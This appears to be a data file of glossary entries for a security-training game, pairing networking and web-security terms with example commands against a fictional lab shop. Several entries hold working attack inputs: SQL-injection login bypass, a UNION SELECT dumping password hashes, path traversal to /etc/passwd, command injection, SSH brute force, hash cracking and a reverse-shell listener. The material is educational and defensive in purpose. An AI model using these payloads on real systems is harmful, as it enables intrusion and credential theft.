  l("sudoers", 'A rule reads: who, where = (as whom) what. "deploy ALL=(ALL) NOPASSWD: /usr/bin/find" lets deploy run find as root without a password. Because find can start other programs, that rule quietly gives away everything.', [["sudo -l", "the rules that apply to you"]], "Editors, find, less and many others can start a shell. Allowing one of them as root is the same as allowing root.");
  l("host", "To take part in a network a machine needs a network card and an address. Most also have a name, because names are easier to remember.", [["nmap -sn 10.10.10.0/24", "which hosts are up?"], ["hostname", "which one am I on?"]]);
  l("server", "It waits at a port. A client connects, sends a request, gets an answer and leaves. One machine can run many servers at once, each at its own port.", [["nmap -sV web01", "which servers run on this machine?"]]);
  l("database", "Data is kept in tables, like sheets with named columns. An application sends a question in SQL and gets rows back. Users normally never reach the database directly, only through the application.", [["nmap -p 3306,5432 10.10.10.40", "is a database port reachable from here?"]], "A database that answers the whole network is a common and serious mistake.");
  l("hexadecimal", 'After 9 come a to f, so one digit counts to 15 and two digits to 255, exactly one byte. The text "Hi" is 48 69 in hex, because H is number 72 and i is 105.', [["echo 4869 | xxd -r -p", "hex to text"], ["xxd notes.txt", "text to hex"]]);
  l("hosts-file", "Each line holds an address and the names that belong to it. The system reads this file before it asks DNS, so an entry here wins. It is handy for tests, and a trap when somebody forgets an old line.", [["cat /etc/hosts", "read it"], ["getent hosts intranet.tayri.lab", "what programs get"], ["sudo sed -i '/intranet/d' /etc/hosts", "remove an old entry"]], "Malware sometimes adds lines here to send you to a false site.");
  l("network", "Machines are joined by cables or Wi-Fi to a switch, and networks are joined to each other by routers. Every message carries the address of the sender and of the receiver, so each device on the way knows what to do with it.", [["ip addr", "which network am I in?"], ["nmap -sn 10.10.10.0/24", "who else is there?"]]);
  l("ip-address", "An IPv4 address is 32 bits, written as four numbers from 0 to 255. The first part names the network and the rest names the machine. The prefix behind it, such as /24, says where the split is.", [["ip addr", "mine is on the inet line"], ["dig +short shop.tayri.lab", "the address behind a name"], ["ping -c 1 10.10.10.20", "does this address answer?"]], "One machine can have several addresses, one for each network card.");
  l("ipv6", "It has 128 bits instead of 32, written in hexadecimal groups with colons. One row of empty groups may be shortened to ::. Most systems use both kinds side by side.", [["ip addr", "look for inet6"]], "If you protect only IPv4 with a firewall, the same service may still be open over IPv6.");
  l("private-ip", "These ranges are free for everyone to use at home or at work, so the same address exists in millions of networks. Internet routers drop them. To get out, NAT swaps the private address for a public one.", [["ip addr", "yours very likely starts with 10. or 192.168."]]);
  l("public-ip", "Each one is unique in the world and handed out by an internet provider. Anything that listens on one gets scanned by strangers within minutes.", [["whois tayri.lab", "ask a public register who owns a name"]]);
  l("subnet", "Your machine compares the first bits of the target with its own. If they are the same, the target is nearby and it delivers directly. If not, it hands the packet to the gateway. Each subnet has two reserved addresses: the first is the network itself and the last is broadcast.", [["ipcalc 192.168.40.0/26", "first, last and number of machines"], ["ip route get 10.20.6.171", '"via" means: not in my subnet']], "With a wrong prefix a machine misjudges who is nearby. Some machines are then reachable and others mysteriously are not.");
  l("cidr", "An address has 32 bits. /24 means the first 24 are fixed, which leaves 8 for machines: 2 to the power 8 is 256 addresses. Each step up halves it: /25 is 128, /26 is 64, /27 is 32. Subtract two for the network and broadcast addresses.", [["ipcalc 192.168.40.0/26", "62 usable addresses"], ["nmap -sn 10.10.10.0/24", "check a whole range"]], "A bigger number after the slash is a smaller network.");
  l("netmask", "Write the mask in bits and it is a row of ones followed by zeros. The ones cover the network part. 255.255.255.0 has 24 ones, so it equals /24. 255.255.255.192 equals /26.", [["ipcalc 192.168.40.0/26", "shows the mask next to the prefix"]]);
  l("broadcast", "It is the last address of the subnet, where all machine bits are 1. In 192.168.40.64/26 the next subnet starts at .128, so the broadcast address is .127. DHCP and other services use broadcasts to find each other.", [["ipcalc 192.168.40.85/26", "read the Broadcast line"]], "Routers do not pass broadcasts on, so they stay inside one network.");
  l("port", 'A packet carries an address and a port number. The address brings it to the machine, and the port tells the system which program should get it. A program "listens" at a port to receive visitors. Numbers below 1024 are kept for well-known services.', [["ss -tulpn", "which ports are open on my machine?"], ["nc -zv web01 80", "is that one open over there?"], ["nmap web01", "all the common ones"]], "Moving a service to an odd number does not hide it. One full scan finds it.");
  l("open-port", 'Knocking means sending a SYN. An open port says SYN-ACK. A closed port says RST, "nobody here", which at least proves the machine is alive. If nothing comes back at all, something swallowed your packet, usually a firewall. That is called filtered.', [["nmap web01", "read the STATE column"], ["nc -zv web01 81", '"refused" means closed']], "A service bound to 127.0.0.1 looks closed from outside, although it is running.");
  l("tcp-flags", "Flags are single bits in every TCP packet that say what it is for. tcpdump shows them as letters: [S] SYN, may I connect? [S.] SYN-ACK, yes. [.] ACK, received. [P.] here is data. [F.] FIN, I am done. [R.] RST, go away.", [["sudo tcpdump -n -c 3 host 10.10.10.20", "watch the flags pass"], ["tcpdump -n -r dmz.pcap 'tcp[tcpflags] == tcp-syn'", "only the packets that start a connection"]], "The dot means ACK. [S] and [S.] look alike but are question and answer.");
  l("protocol", "It fixes who speaks first, what each message looks like and what to do when something goes wrong. Protocols are stacked: HTTP rides on TCP, TCP rides on IP, and IP rides on Ethernet or Wi-Fi.");
  l("packet", "In front of the data sits a header with the sender, the receiver, the port numbers and a counter. Each router reads the receiver address and passes the packet on. The far end puts the pieces back in order.", [["sudo tcpdump -n -c 10 host 10.10.10.20", "one line per packet"], ["sudo tcpdump -n -A -c 5 port 80", "and what is inside"]]);
  l("pcap", "A program like tcpdump writes every packet it sees into a file, with the exact time. You can open the file later, on another machine, as often as you like. That makes it good evidence.", [["tcpdump -n -r cafe.pcap | head -20", "the first packets"], ["tshark -r office.pcap -q -z conv,ip", "an overview: who talked to whom"]], "A capture can contain passwords and private messages. Treat it as carefully as the data itself.");
  l("frame", "The frame carries the MAC address of the next device on the link, not of the final target. The IP packet inside keeps the real source and destination all the way.");
  l("tcp", "After the handshake every piece of data has a number. The receiver confirms what arrived, and the sender repeats what is missing. That costs a little time and makes the connection reliable.", [["ss -tnp", "my open TCP connections"], ["nc -zv web01 80", "open one"]]);
  l("udp", "A packet is simply sent, with no handshake and no confirmation. If it is lost, the program has to notice by itself. Because nothing proves the sender address, it is also easy to fake.", [["dig shop.tayri.lab", "a DNS question normally travels over UDP"]]);
  l("tcp-ip", "It works in four layers: the link (cable or Wi-Fi), the internet layer (IP), the transport layer (TCP or UDP) and the application (HTTP, SSH, DNS). Each wraps the one above it, like an envelope in an envelope.");
  l("handshake", "Both sides pick a starting number for counting their data and confirm that of the other side. That takes three packets. After it, both know that the line works in both directions.", [["sudo tcpdump -n -c 3 host 10.10.10.20", "watch in one terminal: [S], [S.], [.]"], ["nc -zv 10.10.10.20 80", "connect in the other"]], "Many SYNs that are never followed by an ACK are a sign of a scan or a flood.");
  l("icmp", 'It has no ports. Its messages have types: echo request and echo reply for ping, "destination unreachable", and "time exceeded", which traceroute relies on.', [["ping -c 3 web01", "echo request and reply"]], "Blocking all of it breaks useful error messages, so firewalls usually block only some types.");
  l("ttl", "The sender sets it, often to 64. Each router subtracts one, and the router that reaches zero drops the packet and reports it. traceroute uses exactly that to make each router reveal itself.", [["ping -c 1 web01", "the ttl is shown in the reply"], ["traceroute www", "TTL 1, 2, 3 and so on"]]);
  l("hop", "At each hop a router looks only at its own table and picks the next one. No device knows the whole way. If one of them has no matching line, the journey ends there.", [["traceroute www", "one line per hop"]]);
  l("osi", "From the bottom: 1 physical (cables), 2 data link (MAC, switches), 3 network (IP, routers), 4 transport (TCP, ports), 5 session, 6 presentation and 7 application (HTTP, DNS). To find a fault, test from the bottom up.", [["ip link", "layers 1 and 2: is the card up?"], ["ping -c 1 10.10.10.20", "layer 3: does the address answer?"], ["nc -zv web01 80", "layer 4: is the port open?"], ["curl http://shop.tayri.lab/", "layer 7: does the page load?"]]);
  l("mac-address", "It is 48 bits, written as six pairs of hexadecimal digits, and the first three pairs name the maker of the card. Switches use it to deliver inside one network. It never travels past a router.", [["ip link", "mine is after link/ether"], ["ip neigh", "those of machines nearby"]], "If two IP addresses share one MAC address, find out why. It can be harmless, or it can be ARP spoofing.");
  l("arp", 'To send something to a nearby address, your machine calls out to the whole network: "who has 10.20.5.1?" The owner answers with its MAC address. Your machine remembers that for a while, so it does not have to ask for each packet.', [["ip neigh", "what has been remembered"], ["sudo tcpdump -n -c 2 arp", "watch the questions and answers"]], "Any machine can answer, and nobody checks. That weakness has a name: ARP spoofing.");
  l("arp-spoofing", 'The attacker keeps sending "10.40.0.1 is at MY address", although nobody asked. Your machine updates its list and from then on sends traffic for the gateway to the attacker, who passes it on so that nothing seems wrong.', [["ip neigh", "does one MAC address appear twice?"], ["sudo tcpdump -n -c 2 arp", "who keeps announcing the gateway?"], ["traceroute portal.tayri.lab", "is there an extra first hop?"]], "Protection: a permanent entry for the gateway, switches that check ARP answers, and encryption, so that reading along gives nothing.");
  l("dhcp", 'It takes four messages: the new device shouts "discover", the server makes an "offer", the device sends a "request" and the server "acknowledges" it. The address is lent for a limited time, called a lease.', [["ip addr", "the address you were given"], ["ip route", "the gateway you were given"]], "A false DHCP server can hand out itself as gateway and read all traffic.");
  l("dns", "Your machine asks a resolver. If that does not know the answer, it asks from the top down: the root servers, then those of the ending (.lab), then those of tayri.lab. The answer is remembered for as long as its TTL allows.", [["dig shop.tayri.lab", "ask DNS"], ["cat /etc/resolv.conf", "which server do I ask?"], ["ping -c 1 10.10.10.20", "if this works but the name does not, DNS is the problem"]], "Almost every network lets DNS out, which is why attackers like to hide in it.");
  l("dns-record", "A question names a record type and gets only records of that type back. Mail servers in MX records have a number in front, and the lowest is tried first. A CNAME sends you on to another name, which is then looked up in turn.", [["dig shop.tayri.lab", "type A: the address"], ["dig tayri.lab MX", "mail servers"], ["dig tayri.lab NS", "the servers in charge of the domain"]], "Old records are easily forgotten and can point an attacker to machines nobody looks after.");
  l("reverse-dns", "Addresses have their own corner of DNS, with records of type PTR. The owner of the address decides what it says, so it is a hint and no proof of who is behind it.", [["dig -x 10.10.10.75", "which name belongs to this address?"]]);
  l("resolv-conf", 'It is a short text file. Each "nameserver" line gives the address of a DNS server to ask. If the address is wrong, names stop working while plain addresses still work.', [["cat /etc/resolv.conf", "read it"], ['echo "nameserver 10.50.0.53" | sudo tee /etc/resolv.conf', "set it"]], "On many systems a program writes this file, so a change by hand can disappear.");
  l("zone-transfer", "A second DNS server needs a copy of all records, so it asks the first with a request of type AXFR. The first server should answer only that one machine. If it answers anyone, your whole network plan is public.", [["dig tayri.lab NS", "find the server first"], ["dig @ns1.tayri.lab tayri.lab AXFR", "ask it for everything"]], "Protection: allow transfers only to the addresses of your own second server.");
  l("dns-tunnel", "The attacker owns a domain, so every question about it reaches their server. The malware cuts stolen data into pieces and asks for names such as 4c6f67.evil.test. The question itself carries the data out, and nobody has to allow a connection.", [["tshark -r office.pcap -Y 'dns' -T fields -e ip.src -e dns.qry.name", "who asks for which names?"]], "Signs: many long, random-looking names under one domain, all from the same machine.");
  l("dns-spoofing", "The false answer can come from a fake server, from someone in the middle, or from a resolver that was tricked into remembering a lie. DNSSEC signs the real answers so that false ones can be recognised.", [["dig +short shop.tayri.lab", "what does DNS say?"], ["getent hosts shop.tayri.lab", "what does this machine believe?"]]);
  l("domain", "Read it from right to left: the ending (.lab), then the name somebody registered (tayri), then parts the owner adds freely (shop, mail, staging). In paypal.example.com the owner is example.com, not PayPal.", [["whois tayri.lab", "who registered it?"], ["dig tayri.lab NS", "who runs its DNS?"]]);
  l("router", "It has a card in each network it joins. For every packet it looks up the target in its routing table and sends the packet out on the right side. A router can also filter, which makes it a natural place for a firewall.", [["ip route", "which router do I use?"], ["traceroute www", "the routers on the way"]]);
  l("switch", "It learns by watching: when a frame comes in, it notes which MAC address is behind which socket. Later frames for that address go only to that socket, so other machines do not see them.", [], "Because of this, sniffing on a switched network shows mostly your own traffic, unless someone uses ARP spoofing.");
  l("gateway", "For each packet your machine checks whether the target is in its own subnet. If not, the packet goes to the gateway, which takes care of the rest. Without a gateway you can reach your neighbours and nothing else.", [["ip route", 'the address after "default via"'], ["ping -c 2 10.20.5.1", "does it answer?"], ["sudo ip route add default via 10.50.0.1", "set one"]], "The gateway must itself be inside your own subnet. Otherwise you have no way to reach it.");
  l("routing-table", 'Each line says: for this network, use that way. When several lines fit, the most precise one wins, so /24 beats /16. The line "default" fits everything and is used last. If no line fits, the packet cannot be sent.', [["ip route", "read the table"], ["ip route get 10.3.0.10", "which line would be used?"], ["sudo ip route add 10.3.0.0/24 via 10.12.0.2", "add a line"]], "Answers need a way back as well. A route in one direction only is not enough.");
  l("network-interface", 'Each one has its own MAC address and can hold one or more IP addresses. Its state is UP or DOWN. "lo" is not a real card but the machine talking to itself.', [["ip link", "the cards and their state"], ["sudo ip link set eth0 up", "switch one on"]], "If the card is down, nothing above it can work. Check it first.");
  l("loopback", "Packets to 127.0.0.1 never leave the machine. Developers and databases use it on purpose, so that only programs on the same machine can connect.", [["ss -tulpn", "which services listen only on 127.0.0.1?"], ["curl http://localhost:8080/", "open a page that only this machine can see"]], "localhost always means the machine you are typing on. After ssh, that is the other machine.");
  l("bind", "When a program starts to listen, it tells the system on which address. On 127.0.0.1 only local programs reach it. On 0.0.0.0 everybody who can reach the machine can knock.", [["ss -tulpn", 'read the "Local Address:Port" column'], ["nmap -p 3306 10.10.10.40", "compare with the view from outside"]], "If only the machine itself needs a service, bind it to 127.0.0.1. That is safer than relying on a firewall alone.");
  l("socket", "Two sockets make one connection, for instance 10.10.14.5:49152 to 10.10.10.20:80. Your side gets a random high port, and the server uses its known one. That is how you can have many tabs open to the same site.", [["sudo ss -tnp", "local socket, peer socket, program"]]);
  l("nat", "When a packet leaves, the router replaces the private sender address with its own public one and notes the port. When the answer comes back to that port, it looks up the note and passes it on. Port forwarding is a permanent note for connections from outside.", [], "It hides machines from outside, but it is no firewall: anything that connects out by itself still gets out.");
  l("lan", "Machines in it talk directly through a switch or Wi-Fi, without a router. That is fast, and it means a broken-into laptop can reach its neighbours straight away.", [["nmap -sn 10.10.10.0/24", "who is on my LAN?"]]);
  l("wan", "Local networks are joined over long distances by lines from telecom companies. Speeds are lower and delays higher than inside a building, and you do not control the part in between, so encrypt what crosses it.");
  l("vlan", "The switch gives each frame a number and passes it only to ports with the same number. To get from one VLAN to another, traffic has to go through a router, and there a firewall can decide.", [], "A VLAN separates only as well as the rules on the router between them.");
  l("segmentation", "You put machines with the same job in one zone, such as office, servers and guests, each in its own subnet. A router with firewall rules joins the zones. Write down which connections are really needed, allow those, and deny the rest.", [["nc -zv db 5432", "test from the guest side"], ["sudo ufw default deny routed", "on the router: close everything else"], ["sudo ufw route allow from 10.30.10.0/24 to 10.30.20.10 port 80", "and open what is needed"]], "Traffic inside one zone never passes the router, so its rules do not apply there.");
  l("dmz", "Rules on both sides control it: the internet may reach the web server in the DMZ, and that server may reach only what it needs inside, for instance one database port.");
  l("vpn", "Your packets are encrypted, wrapped inside new packets and sent to the VPN server, which unwraps them and passes them on. To the network inside you seem to be sitting there.", [], "A VPN hides your traffic from the network you are on. The company that runs the VPN server can still see where it goes.");
  l("proxy", "It ends your connection and opens a new one to the target. That lets it filter, log or store pages. A reverse proxy sits in front of servers instead and spreads the visitors over them.");
  l("bandwidth", "It is counted in bits, not bytes, so 100 Mbit/s moves about 12 megabytes per second. The slowest link on the way sets the limit.");
  l("latency", "Distance, the number of routers and waiting lines all add to it. A line can have a lot of bandwidth and still feel slow because each question takes long to be answered.", [["ping -c 3 web01", "read time= in ms"]]);
  l("ssh-protocol", "First both sides agree on a secret without ever sending it. Then the server shows its host key, which your machine remembers from last time. Only after that do you log in, and every byte is encrypted.", [["ssh deploy@web01", "log in"], ["nmap -p 22 web01", "is it reachable?"], ["sudo cat /etc/ssh/sshd_config", "how is the server set up?"]], "A warning that the host key has changed can mean the server was reinstalled, or that someone is in between. Find out which.");
  l("ftp", "It uses one connection for commands and another for the files. User name and password travel as readable text, so anyone who captures the traffic has them.");
  l("telnet", "Each key you press is sent as it is. It is still found on old devices, where it should be switched off.");
  l("smb", 'A client connects to port 445, logs in and opens a "share", a folder on the server. Weak passwords and shares open to everybody make it a favourite target, and ransomware uses it to lock files on servers.', [["nmap -p 445 files01", "is it reachable?"]], "Never leave port 445 open to the internet.");
  l("http", "The browser sends a method and a path, such as GET /products, plus some headers. The server answers with a status code, headers and the page. Each request stands alone, so sites use cookies to remember you.", [["curl -i http://shop.tayri.lab/", "the whole answer"], ["sudo tcpdump -n -A -c 5 port 80", "and why anyone on the way can read it"]]);
  l("https", "Before the first request, both sides set up TLS: the server shows a certificate and they agree on a key. After that the same HTTP conversation continues, scrambled. The site name is still visible at the start, but the page and the password are not.", [["tshark -r cafe.pcap -Y 'tls.handshake.extensions_server_name' -T fields -e tls.handshake.extensions_server_name", "the site names that still leak"]], "The padlock says nobody is listening in. It does not say the site is honest.");
  l("url", "http://shop.tayri.lab/invoice?id=1041 has four parts: the protocol (http), the machine (shop.tayri.lab), the page (/invoice) and the input (id=1041). A port can follow the machine name, as in :8080.", [['curl "http://shop.tayri.lab/products?category=bags"', "change the last part and see what happens"]]);
  l("parameter", "After the ? come pairs of name=value, joined by &. Form data has the same shape but travels in the body of the request. The user controls all of it, including fields the page never shows.", [['curl "http://shop.tayri.lab/products?category=camp"', "in the address"], ['curl -d "user=nora&pass=x" http://shop.tayri.lab/login', "in the body"]], "Testers try every parameter with a quote, a ../ and a ; to see whether the server handles it safely.");
  l("http-status", 'The first digit tells the kind: 2 is success, 3 is "go somewhere else", 4 is a mistake on your side and 5 is a problem on the server. In a log, many 404s from one address point to a tool guessing pages, and many 401s to password guessing.', [["curl -i http://shop.tayri.lab/admin", "the code is on the first line"], ['grep " 403 " access.log', "who was refused?"]], "After a login form, a 302 often means success: you are being sent on to the next page.");
  l("http-header", 'Each is one line, "Name: value", sent before the page. Set-Cookie hands you a cookie, Location says where a redirect goes, and Server may give away the software version. Browsers hide them, but tools show them.', [["curl -i http://shop.tayri.lab/", "read the headers of an answer"]], "Headers sent by a visitor can be faked like any other input.");
  l("cookie", 'The server sends "Set-Cookie: session=abc". From then on your browser adds "Cookie: session=abc" to each request, and the server looks up who that is. The cookie stands in for your password until it expires.', [['curl -i -d "user=nora&pass=PASSWORD" http://shop.tayri.lab/login', "copy the value from Set-Cookie"], ['curl -b "session=VALUE" http://shop.tayri.lab/invoice?id=1041', "send it along"]], "Mark session cookies HttpOnly, so scripts cannot read them, and Secure, so they travel only over HTTPS.");
  l("session", "After a correct login the server makes a long random number, remembers that it belongs to you and gives it to you as a cookie. Logging out deletes it on the server.", [['curl -b "session=VALUE" http://shop.tayri.lab/admin', "show the number, get in"]], "If the number can be guessed or stolen, the password no longer matters.");
  l("html", "Text is marked with tags: <h1> starts a heading, <a> a link, and <form> an input form. The browser receives all of it, including comments and hidden fields, and only then decides what to draw.", [["curl -s http://10.10.10.20/", "read the source; comments start with <!--"]], "Never leave a password or an internal note in the page source.");
  l("javascript", "The browser downloads it with the page and runs it with access to that page: it can read what you type, change what you see and send requests as you. That power is why XSS is dangerous.", [], "Checks done in JavaScript are only a convenience. An attacker skips the page and talks to the server directly.");
  l("api", "Instead of a page with a layout you get plain data back, often in a format called JSON. Phone apps talk to their servers this way.", [], "An API needs the same checks as a page. Who is asking, and may they see this?");
  l("nginx", "It listens at ports 80 and 443, reads each request and either sends a file or passes the request to an application behind it. Its settings are under /etc/nginx, and it runs as the user www-data.", [["nmap -sV web01", "see it from outside"], ["sudo systemctl restart nginx", "load new settings"]]);
  l("robots", 'It is a list of "Disallow: /path" lines for well-behaved search engines. Everyone can open it, so a secret path written there is no longer secret.', [["curl http://shop.tayri.lab/robots.txt", "read it"]], "Protect private pages with a login, not with this file.");
  l("sql", "A question reads almost like English: SELECT which columns FROM which table WHERE a condition is true. Text values stand between single quotes, and -- starts a comment.", [[`curl "http://shop.tayri.lab/products?category=bags'"`, "an error message can show you the query"]]);
  l("query", "The app fills your input into a prepared question and sends it. The Log Search window works in a similar way: you combine filters such as type:ssh_fail and get back the events that match.");
  l("sql-injection", "The app writes: SELECT ... WHERE name = 'YOUR INPUT'. If you type a single quote, you close the text early, and whatever comes next is read as SQL. With admin' -- - the rest of the line, including the password check, becomes a comment.", [[`curl -s "http://shop.tayri.lab/products?category=bags'"`, "one quote: does it cause an SQL error?"], [`curl -s -i -d "user=admin' -- -&pass=x" http://shop.tayri.lab/login`, "log in without the password"]], 'The fix is parameterized queries. Trying to filter out "bad" characters always misses some.');
  l("union-select", "UNION puts two results under each other. Both must have the same number of columns, so an attacker first finds out how many the page uses. Then they select columns from another table, and the page prints them as if they were products.", [[`curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`, "names and hashes appear in the product table"]], 'The category "x" does not exist on purpose, so that only the stolen rows are shown.');
  l("prepared-statement", "The app sends the query with a ? where the value belongs, and the value separately. The database has already understood the query before it sees your input, so a quote in it is just a quote.", [["sudo cat /etc/shop/shop.conf", "unsafe_sql = no switches the shop to this"], ["sudo systemctl restart nginx", "and makes it count"]]);
  l("xss", "A page prints something a visitor wrote, such as a review. If it is not escaped and contains <script>, the browser of the next visitor runs it as part of the site. The script then has the same access as that visitor.", [["curl http://shop.tayri.lab/reviews", "where does the site show what others wrote?"]], "The victim does nothing wrong. Opening a page they trust is enough.");
  l("escaping", "< becomes &lt; and > becomes &gt;. The browser shows the characters but no longer sees a tag. It has to happen at the moment of printing, and in the right way for that place.", [["sudo sed -i 's/escape_html = no/escape_html = yes/' /etc/shop/shop.conf", "switch it on in the shop"]]);
  l("idor", "The page checks that you are logged in, but not that the thing you ask for is yours. Because the numbers follow each other, you can simply try the next one. The fix is one question on the server: does this belong to the person asking?", [['curl -b "session=VALUE" "http://shop.tayri.lab/invoice?id=1042"', "an invoice that is not yours"]], "Making numbers harder to guess is not a fix. The check is.");
  l("lfi", 'The server glues your file name to a folder: /var/www/shop/manuals/ + stove.txt. Two dots mean "one folder up", so enough ../ brings you to the top, and from there you can name any file the web server may read.', [['curl "http://shop.tayri.lab/download?file=stove.txt"', "the normal use"], ['curl "http://shop.tayri.lab/download?file=../../../../etc/passwd"', "climb out and read another file"]], "Too many ../ do no harm, because above / you simply stay at /. The fix is to check that the final path is still inside the folder.");
  l("command-injection", 'The page builds a command line such as "ping -c 1 " + your input and gives it to a shell. In a shell, ; ends one command and starts another. Your part then runs with the rights of the web server.', [['curl -d "host=127.0.0.1; id" http://shop.tayri.lab/admin/ping', "which user does it run as?"]], "The fix is to start the program directly, without a shell, and to accept only input that looks like an address.");
  l("input-validation", 'You describe what is allowed, for example "only digits, at most six", and refuse everything else. A list of forbidden things is weaker, because attackers find what you forgot.', [], "Validate on the server. It works together with parameterized queries and escaping and does not replace them.");
  l("authentication", "There are three kinds of proof: something you know (a password), something you have (a phone or key) and something you are (a fingerprint). Using two different kinds is much stronger than two passwords.", [["ssh -i backup_key backup@files01", "proof by key"]]);
  l("authorization", "It comes after the login and has to be checked for every single action, on the server. On Linux, file permissions and sudo rules do this job. On a website, the app has to do it itself.", [["sudo -l", "what may I do here?"], ["ls -l /etc/shadow", "who may read this?"]]);
  l("pentest", "It follows fixed steps: agree on the scope in writing, look around, find weaknesses, prove a few of them carefully, and write down how to fix them. The report is the real product.", [], "Without written permission the same actions are a crime.");
  l("scope", "It names address ranges, domains and times, and says what is forbidden, for instance attacks that could stop a service. If you find something interesting outside it, you ask first.", [["nmap -sn 10.10.10.0/24", "stay inside the range you were given"]]);
  l("reconnaissance", "Passive recon asks others: DNS, public registers, search engines. The target notices nothing. Active recon touches the target, for instance with a scan, and leaves traces. Work from wide to narrow: which machines, which ports, which software.", [["dig tayri.lab NS", "start with public information"], ["nmap -sn 10.10.10.0/24", "then: which machines?"], ["nmap -sV web01", "then: which software?"]], "Write everything down. A small detail from the start often opens the door later.");
  l("enumeration", "You take one service at a time and ask it for all it will tell: version, user names, folders, settings. Being thorough here matters more than clever tricks later.", [["nmap -sV web01", "versions"], ["gobuster dir -u http://shop.tayri.lab -w /usr/share/wordlists/dirs.txt", "pages"]]);
  l("ping-sweep", "On a local network nmap asks with ARP. Further away it sends ping and a few other small packets. Every address that answers is listed as up.", [["nmap -sn 10.10.10.0/24", "all 256 addresses in a few seconds"]], "A machine that ignores ping can be missed.");
  l("port-scan", "The scanner sends a SYN to each port and sorts the replies: SYN-ACK is open, RST is closed, silence is filtered. In a capture it looks like one address trying many ports within seconds, most of them refused.", [["nmap web01", "do it"], ["tcpdump -n -r dmz.pcap 'tcp[tcpflags] == tcp-syn'", "recognise it in a capture"]], "A normal visitor uses one or two ports. Dozens in one second is a tool.");
  l("banner", 'Many services speak first. SSH, for example, sends a line like "SSH-2.0-OpenSSH_9.2". With the version, an attacker can look up known holes.', [["nc web01 22", "connect and read"], ["nmap -sV web01", "let nmap collect them"]], "Hiding the banner helps a little. Updating the software helps a lot.");
  l("vulnerability", "It can be a programming mistake, a careless setting or a weak password. How bad it is depends on what an attacker gains and how easily they can reach it.", [["nmap -sV web01", "an old version is the first hint"]]);
  l("exploit", "It sends input the program did not expect, in just the right shape to make it do something else. Typing a quote into a badly built login form is already a very simple one.");
  l("cve", "The ID holds the year and a number. The entry says which versions are affected, and usually comes with a score from 0 to 10 for how serious it is. The normal routine is: find your version, look it up, install the update.", [["nmap -sV web01", "first, know your versions"]]);
  l("zero-day", "The name means the maker has had zero days to fix it. You cannot patch it, so other layers have to help: few open ports, separated networks, and someone watching the logs.");
  l("payload", "The exploit opens the door, and the payload is what walks in. It can be a single command, a reverse shell or a complete program.", [['curl -d "host=127.0.0.1; id" http://shop.tayri.lab/admin/ping', "here the payload is just: id"]]);
  l("brute-force", "There are two kinds. Online, you try passwords on a live login: slow, and every failure is logged. Offline, you have stolen the hashes and guess on your own machine: fast and silent.", [["hydra -l deploy -P /usr/share/wordlists/common.txt ssh://web01", "online"], ['sudo grep "Failed password" /var/log/auth.log', "what the defender sees"]], "Many failures from one address and then a success is the pattern to look for: they got in.");
  l("wordlist", "People pick passwords that are easy to remember, so the same few thousand cover a surprising share of them. Lists are built from real leaks. The same idea works for page names, such as admin, backup and test.", [["head /usr/share/wordlists/common.txt", "look inside one"], ["wc -l /usr/share/wordlists/common.txt", "how many guesses?"]], "A long random password is in no list.");
  l("credential-stuffing", "One hacked website leaks its passwords. Programs then try each pair on mail, bank and company logins. The password is correct at once, so there is no guessing to notice.", [["ssh USER@shop.tayri.lab", "does the password from one place work in another?"]], "A different password for every service, kept in a password manager, stops it.");
  l("credentials", "They turn up in settings files, scripts, notes and command history. Attackers search for those first, because logging in normally raises less suspicion than breaking in.", [["grep -r password /var/www 2>/dev/null", "search files for them"]]);
  l("cracking", "Take a guess, hash it, compare it with the stolen hash, and repeat. With a fast hash such as MD5 a graphics card does this billions of times per second. With a slow one such as bcrypt it manages only thousands.", [["john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt h.txt", "try a list"], ["hashid 5f4dcc3b5aa765d61d8327deb882cf99", "not sure which hash it is?"]], "Length helps more than strange characters. Each extra character multiplies the work.");
  l("foothold", "It often comes from a guessed password, a hole in a website or a phishing mail. The first thing to do is look around: who am I, where am I, what may I run?", [["id", "who am I?"], ["sudo -l", "what may I run as root?"], ["ls -la ~", "what is lying around?"]]);
  l("privilege-escalation", "You look for something that runs with more rights than you have and that you can influence: a sudo rule, a SUID program, a root job whose script you can change, or a password in a file. Then you make it work for you.", [["sudo -l", "sudo rules"], ["find / -perm -4000 2>/dev/null", "SUID programs"], ["cat /etc/cron.d/*", "jobs that run as root"]], "In a log it shows as a user number changing from 1000 to 0. That should never happen without a reason.");
  l("reverse-shell", "You wait at a port on your machine. On the victim you start a shell whose input and output are tied to a connection to that port. What you type travels there, and the results come back.", [["nc -lvnp 4444", "first wait, in a second terminal"], ["sudo ss -tnp", "defender: look for a shell with a connection to outside"]], "Defence: servers rarely need to open connections to the internet, so block outgoing traffic they do not need.");
  l("backdoor", "It can be an extra account, a key added to authorized_keys, a changed program, or something that calls out at fixed times. After a break-in, assume there is more than one.", [["cat ~/.ssh/authorized_keys", "any key you do not know?"], ["sudo ss -tnp", "any connection you cannot explain?"], ["awk -F: '$3 == 0 {print $1}' /etc/passwd", "any second root account?"]]);
  l("persistence", "Attackers tie themselves to something that happens anyway: a cron job, a service, a login. If you remove only the running program, that something starts it again. Remove the cause first, then the program.", [["cat /etc/cron.d/*", "scheduled jobs"], ["cat ~/.ssh/authorized_keys", "login keys"], ["awk -F: '$3 == 0 {print $1}' /etc/passwd", "hidden administrators"]], "After cleaning, wait and look again. If it comes back, you missed one.");
  l("lateral-movement", "From the first machine they look for passwords, keys and open ports on its neighbours, and log in there. Step by step they reach the machine they really want.", [["nmap -sn 10.10.10.0/24", "what can be reached from here?"]], "Separate networks and different passwords per machine make each step hard.");
  l("exfiltration", "Data leaves as an ordinary download, through a web page, or hidden in DNS questions. Defenders look at amounts and destinations: why does this machine send so much, to somewhere new, at night?", [["tshark -r office.pcap -q -z conv,ip", "who sent how much to whom?"]]);
  l("beacon", "The malware asks its controller for orders at fixed times, for instance every minute, usually over port 443 so that it blends in. You cannot read the contents, but the regular rhythm gives it away.", [["tcpdump -ttt -n -r office.pcap 'dst host ADDRESS and tcp[tcpflags] == tcp-syn'", "the time between two connections"]], "Not every regular connection is bad. Update checks and clocks have a rhythm too, so also look at who is on the other side.");
  l("kill-chain", "Each stage needs the one before it. That is good news for defenders: they do not have to stop everything, only one link. The earlier, the cheaper.", [], "In live defense mode you see all the stages: scan, guess, log in, become root, hide, steal.");
  l("malware", "It arrives by mail, by download or through a hole, then usually does three things: makes sure it starts again, calls its controller, and does its job. You can look for each of those.", [["ps aux", "programs from odd folders"], ["sudo ss -tnp", "connections to unknown places"], ["strings suspicious.bin", "addresses and texts inside a file"]]);
